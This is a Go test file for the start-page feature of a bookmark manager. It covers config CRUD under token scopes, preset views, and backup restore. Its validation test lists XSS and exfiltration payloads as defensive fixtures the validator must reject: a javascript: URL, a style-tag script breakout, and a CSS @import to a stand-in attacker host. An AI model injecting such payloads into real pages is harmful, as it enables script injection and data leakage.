package core_test

import (
	"context"
	"errors"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/ogas1024/markhub/internal/core"
	"github.com/ogas1024/markhub/internal/domain"
	"github.com/ogas1024/markhub/internal/store"
	"github.com/ogas1024/markhub/internal/urlnorm"
)

func setupStartPageEnv(t *testing.T) (*store.Store, *core.Library, *core.StartPage, *core.Backup) {
	t.Helper()
	ctx := context.Background()
	st, err := store.Open(ctx, filepath.Join(t.TempDir(), "startpage.db"))
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })

	now := time.Date(2026, 12, 24, 10, 0, 0, 0, time.UTC)
	clock := func() time.Time { return now }

	lib := core.NewLibrary(st, core.LibraryOptions{
		Normalizer: urlnorm.MustDefault(),
		Now:        clock,
	})
	sp := core.NewStartPage(st, core.StartPageOptions{
		SmartLists: lib,
		Now:        clock,
	})
	bk := core.NewBackup(st, core.BackupOptions{
		Now: clock,
	})
	return st, lib, sp, bk
}

func TestStartPageDefaultsCRUDAndViewBundling(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	_, lib, sp, _ := setupStartPageEnv(t)

	admin := domain.Principal{Method: domain.AuthMethodSession, Actor: "ogas"}
	ro := domain.Principal{Method: domain.AuthMethodToken, Actor: "ro-agent", TokenScope: domain.ScopeReadOnly}
	rw := domain.Principal{Method: domain.AuthMethodToken, Actor: "rw-agent", TokenScope: domain.ScopeReadWrite}

	// 1. Default config is returned before anything is saved.
	defCfg, err := sp.GetConfig(ctx, ro)
	if err != nil {
		t.Fatalf("GetConfig default: %v", err)
	}
	if defCfg.SchemaVersion != domain.StartPageSchemaVersion || len(defCfg.Presets) < 2 || defCfg.DefaultPresetID != "work" {
		t.Fatalf("unexpected default config: %+v", defCfg)
	}

	// 2. Seed items + a SmartList to pin on /start.
	if _, err := lib.CreateItem(ctx, admin, core.CreateItemInput{
		URL:   "https://www.bilibili.com/video/BV1xx411c7mD",
		Title: "OpenWrt 家庭网络实战",
	}); err != nil {
		t.Fatalf("CreateItem bilibili: %v", err)
	}
	if _, err := lib.CreateItem(ctx, admin, core.CreateItemInput{
		URL:   "https://github.com/ogas1024/markhub",
		Title: "ogas1024/markhub",
	}); err != nil {
		t.Fatalf("CreateItem github: %v", err)
	}

	sl, err := lib.CreateSmartList(ctx, admin, core.CreateSmartListInput{
		Name:      "B站视频精选",
		QueryText: "platform=bilibili AND kind=video",
	})
	if err != nil {
		t.Fatalf("CreateSmartList: %v", err)
	}

	customCfg := domain.StartPageConfig{
		SchemaVersion:   1,
		DefaultPresetID: "work",
		Presets: []domain.StartPagePreset{
			{
				ID:          "WORK", // normalized to lowercase
				Name:        "日常工作台",
				Description: "开发与视频视图",
				Modules: domain.StartPageModules{
					Search: domain.StartSearchModule{
						Enabled:     true,
						Placeholder: "搜索常用收藏…",
						Autofocus:   true,
					},
					QuickLinks: domain.StartQuickLinksModule{
						Enabled: true,
						Columns: 3,
						Groups: []domain.StartLinkGroup{
							{
								ID:    "dev",
								Title: "开发工具",
								Links: []domain.StartQuickLink{
									{Title: "GitHub", URL: "https://github.com", Subtitle: "代码托管"},
									{Title: "待审计划", URL: "/plans"},
								},
							},
						},
					},
					SmartLists: domain.StartSmartListsModule{
						Enabled: true,
						Columns: 2,
						Sections: []domain.StartSmartListSection{
							{SmartListID: sl.ID, Limit: 5},
							{SmartListID: "smt_01JDELETED", Title: "已删除视图", Limit: 4},
						},
					},
				},
				CustomCSS: ".mh-start-page { --mh-start-max-width: 1080px; }",
			},
			{
				ID:   "study",
				Name: "专注学习",
				Modules: domain.StartPageModules{
					Search:     domain.StartSearchModule{Enabled: true, Autofocus: false},
					QuickLinks: domain.StartQuickLinksModule{Enabled: false, Columns: 2},
					SmartLists: domain.StartSmartListsModule{Enabled: true, Columns: 1, Sections: []domain.StartSmartListSection{
						{SmartListID: sl.ID, Title: "稍后精看", Limit: 3},
					}},
				},
			},
		},
	}

	// 3. read_only token cannot mutate /start config.
	if _, err := sp.UpdateConfig(ctx, ro, customCfg); !errors.Is(err, domain.ErrForbidden) {
		t.Fatalf("read_only UpdateConfig: got %v, want ErrForbidden", err)
	}

	// 4. read_write token (external Agent) can update /start config.
	saved, err := sp.UpdateConfig(ctx, rw, customCfg)
	if err != nil {
		t.Fatalf("read_write UpdateConfig: %v", err)
	}
	if saved.Presets[0].ID != "work" || saved.UpdatedAt == nil {
		t.Fatalf("expected normalized preset id and updated_at, got %+v", saved)
	}

	// 5. GetView resolves default preset, executes live SmartList, and gracefully flags missing SmartList.
	view, err := sp.GetView(ctx, ro, "")
	if err != nil {
		t.Fatalf("GetView default: %v", err)
	}
	if view.ActivePreset.ID != "work" {
		t.Fatalf("active preset = %q, want work", view.ActivePreset.ID)
	}
	if len(view.SmartListSections) != 2 {
		t.Fatalf("expected 2 smartlist sections, got %d", len(view.SmartListSections))
	}
	if view.SmartListSections[0].Missing || view.SmartListSections[0].Title != "B站视频精选" || len(view.SmartListSections[0].Items) != 1 {
		t.Fatalf("unexpected live section[0]: %+v", view.SmartListSections[0])
	}
	if !view.SmartListSections[1].Missing || view.SmartListSections[1].Title != "已删除视图" {
		t.Fatalf("expected missing section[1] to degrade gracefully, got %+v", view.SmartListSections[1])
	}

	// 6. Explicit preset selection & unknown preset fallback.
	studyView, err := sp.GetView(ctx, admin, "study")
	if err != nil {
		t.Fatalf("GetView study: %v", err)
	}
	if studyView.ActivePreset.ID != "study" || len(studyView.SmartListSections) != 1 || studyView.SmartListSections[0].Title != "稍后精看" {
		t.Fatalf("unexpected study view: %+v", studyView)
	}

	fallbackView, err := sp.GetView(ctx, admin, "nonexistent")
	if err != nil {
		t.Fatalf("GetView fallback: %v", err)
	}
	if fallbackView.ActivePreset.ID != "work" {
		t.Fatalf("expected fallback to default preset work, got %q", fallbackView.ActivePreset.ID)
	}
}

func TestStartPageValidationSecurityGuardrails(t *testing.T) {
	t.Parallel()

	basePreset := func() domain.StartPagePreset {
		return domain.StartPagePreset{
			ID:   "work",
			Name: "Work",
			Modules: domain.StartPageModules{
				Search:     domain.StartSearchModule{Enabled: true},
				QuickLinks: domain.StartQuickLinksModule{Enabled: true, Columns: 3},
				SmartLists: domain.StartSmartListsModule{Enabled: true, Columns: 2},
			},
		}
	}

	cases := []struct {
		name string
		cfg  domain.StartPageConfig
	}{
		{
			name: "empty presets",
			cfg:  domain.StartPageConfig{SchemaVersion: 1, Presets: nil},
		},
		{
			name: "bad schema version",
			cfg:  domain.StartPageConfig{SchemaVersion: 2, Presets: []domain.StartPagePreset{basePreset()}},
		},
		{
			name: "invalid preset id",
			cfg: func() domain.StartPageConfig {
				p := basePreset()
				p.ID = "../bad"
				return domain.StartPageConfig{Presets: []domain.StartPagePreset{p}}
			}(),
		},
		{
			name: "duplicate preset id",
			cfg:  domain.StartPageConfig{Presets: []domain.StartPagePreset{basePreset(), basePreset()}},
		},
		{
			name: "unknown default preset id",
			cfg:  domain.StartPageConfig{DefaultPresetID: "missing", Presets: []domain.StartPagePreset{basePreset()}},
		},
		{
			name: "javascript link url",
			cfg: func() domain.StartPageConfig {
				p := basePreset()
				p.Modules.QuickLinks.Groups = []domain.StartLinkGroup{{
					Title: "Bad",
					Links: []domain.StartQuickLink{{Title: "XSS", URL: "javascript:alert(1)"}},
				}}
				return domain.StartPageConfig{Presets: []domain.StartPagePreset{p}}
			}(),
		},
		{
			name: "protocol relative url",
			cfg: func() domain.StartPageConfig {
				p := basePreset()
				p.Modules.QuickLinks.Groups = []domain.StartLinkGroup{{
					Title: "Bad",
					Links: []domain.StartQuickLink{{Title: "Open", URL: "//evil.example/phish"}},
				}}
				return domain.StartPageConfig{Presets: []domain.StartPagePreset{p}}
			}(),
		},
		{
			name: "css style breakout",
			cfg: func() domain.StartPageConfig {
				p := basePreset()
				p.CustomCSS = "body { color: red; } </style><script>alert(1)</script>"
				return domain.StartPageConfig{Presets: []domain.StartPagePreset{p}}
			}(),
		},
		{
			name: "css @import exfiltration",
			cfg: func() domain.StartPageConfig {
				p := basePreset()
				p.CustomCSS = `@import url("https://evil.example/leak.css");`
				return domain.StartPageConfig{Presets: []domain.StartPagePreset{p}}
			}(),
		},
		{
			name: "css obfuscated style breakout",
			cfg: func() domain.StartPageConfig {
				p := basePreset()
				p.CustomCSS = "</  STYLE><img src=x>"
				return domain.StartPageConfig{Presets: []domain.StartPagePreset{p}}
			}(),
		},
		{
			name: "css exceeds size limit",
			cfg: func() domain.StartPageConfig {
				p := basePreset()
				p.CustomCSS = strings.Repeat("a", domain.MaxStartPageCustomCSSBytes+1)
				return domain.StartPageConfig{Presets: []domain.StartPagePreset{p}}
			}(),
		},
		{
			name: "smartlist limit out of range",
			cfg: func() domain.StartPageConfig {
				p := basePreset()
				p.Modules.SmartLists.Sections = []domain.StartSmartListSection{{SmartListID: "smt_1", Limit: 51}}
				return domain.StartPageConfig{Presets: []domain.StartPagePreset{p}}
			}(),
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := core.ValidateAndNormalizeStartPageConfig(tc.cfg); !errors.Is(err, domain.ErrInvalidInput) {
				t.Fatalf("%s: got err=%v, want ErrInvalidInput", tc.name, err)
			}
		})
	}
}

func TestStartPageFullExportRestoreRoundTrip(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	_, _, sp1, bk1 := setupStartPageEnv(t)
	admin := domain.Principal{Method: domain.AuthMethodSession, Actor: "ogas"}

	cfg := domain.DefaultStartPageConfig()
	cfg.Presets[0].CustomCSS = ".mh-start-page { --mh-start-max-width: 960px; }"
	cfg.Presets[0].Modules.QuickLinks.Groups = append(cfg.Presets[0].Modules.QuickLinks.Groups, domain.StartLinkGroup{
		ID:    "docs",
		Title: "文档",
		Links: []domain.StartQuickLink{{Title: "Go Docs", URL: "https://pkg.go.dev"}},
	})
	if _, err := sp1.UpdateConfig(ctx, admin, cfg); err != nil {
		t.Fatalf("UpdateConfig: %v", err)
	}

	art, err := bk1.ExportFull(ctx, admin, "json")
	if err != nil {
		t.Fatalf("ExportFull: %v", err)
	}

	// Restore into a fresh empty database and verify start_page_config survives identically.
	_, _, sp2, bk2 := setupStartPageEnv(t)
	report, err := bk2.RestoreFullJSON(ctx, admin, art.Data)
	if err != nil {
		t.Fatalf("RestoreFullJSON: %v", err)
	}
	if !report.StartPageRestored {
		t.Fatalf("expected StartPageRestored=true, got %+v", report)
	}

	restored, err := sp2.GetConfig(ctx, admin)
	if err != nil {
		t.Fatalf("GetConfig after restore: %v", err)
	}
	if restored.Presets[0].CustomCSS != cfg.Presets[0].CustomCSS {
		t.Fatalf("custom_css mismatch: got %q, want %q", restored.Presets[0].CustomCSS, cfg.Presets[0].CustomCSS)
	}
	if len(restored.Presets[0].Modules.QuickLinks.Groups) != len(cfg.Presets[0].Modules.QuickLinks.Groups) {
		t.Fatalf("groups count mismatch: got %d, want %d", len(restored.Presets[0].Modules.QuickLinks.Groups), len(cfg.Presets[0].Modules.QuickLinks.Groups))
	}
}
